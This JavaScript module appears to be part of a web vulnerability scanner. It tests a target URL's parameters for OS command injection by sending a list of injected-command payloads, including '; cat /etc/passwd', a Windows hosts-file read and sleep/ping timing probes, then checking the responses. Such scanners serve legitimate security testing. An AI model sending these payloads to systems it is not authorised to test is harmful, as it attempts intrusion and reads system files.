const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanCommandInjection(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const params = [...parsed.searchParams.entries()];
    const allKeys = new Set(params.map(([k]) => k));
    if (crawlData && crawlData.params) crawlData.params.forEach(p => allKeys.add(p));

    if (allKeys.size === 0) {
        results.push(makeResult('commandInjection', 'No params to test', 'info', ''));
        return results;
    }

    const marker = 'bughunter7probe7cmd';
    const payloads = [
        { p: `; echo ${marker}`, n: 'Semicolon echo', sig: [marker] },
        { p: `| echo ${marker}`, n: 'Pipe echo', sig: [marker] },
        { p: `&& echo ${marker}`, n: 'AND echo', sig: [marker] },
        { p: `|| echo ${marker}`, n: 'OR echo', sig: [marker] },
        { p: `\`echo ${marker}\``, n: 'Backtick echo', sig: [marker] },
        { p: `$(echo ${marker})`, n: 'Subshell echo', sig: [marker] },
        { p: '; cat /etc/passwd', n: 'Unix cat passwd', sig: ['root:', 'bin:'] },
        { p: '| type C:\\Windows\\System32\\drivers\\etc\\hosts', n: 'Win hosts', sig: ['localhost'] },
        { p: `; sleep 5`, n: 'Unix sleep', time: true },
        { p: `| timeout /t 5`, n: 'Win timeout', time: true },
        { p: `& ping -c 5 127.0.0.1`, n: 'Unix ping', time: true },
        { p: `%0a echo ${marker}`, n: 'Newline echo', sig: [marker] },
        { p: `';echo ${marker};'`, n: 'Quote-break echo', sig: [marker] },
        { p: `";echo ${marker};"`, n: 'DQ-break echo', sig: [marker] }
    ];

    // Helper: ignore SPA shell/canonical artifacts
    function isSPAArtifact(body) {
        return /window\.__INITIAL_STATE__|canonical|react-root|spa-shell|404|error/i.test(body);
    }

    for (const key of allKeys) {
        for (const { p, n, sig, time } of payloads) {
            try {
                const testUrl = new URL(targetUrl);
                testUrl.searchParams.set(key, p);
                const res = await fetchPage(testUrl.toString(), { timeout: time ? 12000 : 8000 });
                results._requestLog.push(logRequest('GET', testUrl.toString(), res.status, res._elapsed, `cmdi:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                if (isSPAArtifact(body)) continue;

                if (sig) {
                    for (const s of sig) {
                        // Only flag if reflected in command output context (not generic error/canonical)
                        if (body.includes(s) && /root:|bin:|localhost|bughunter7probe7cmd/.test(body)) {
                            results.push(makeResult('commandInjection', `CMD Injection: ${key} (${n})`, 'critical',
                                `OS command execution confirmed! Found \"${s}\" in response.`, { parameter: key, payload: n }));
                            break;
                        }
                    }
                }
                if (time && res._elapsed > 4500) {
                    results.push(makeResult('commandInjection', `Time-based CMDi: ${key} (${n})`, 'high',
                        `Response delayed ${res._elapsed}ms \u2014 possible command injection.`, { parameter: key, elapsed: res._elapsed }));
                }
            } catch (err) {
                if (time && err.code === 'ECONNABORTED') {
                    results.push(makeResult('commandInjection', `Timeout CMDi: ${key} (${n})`, 'high', 'Request timed out with time-based payload.'));
                }
            }
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('commandInjection', `No CMDi in ${allKeys.size} param(s)`, 'info', `Tested ${payloads.length} payloads.`));
    }
    return results;
}
module.exports = { scanCommandInjection };
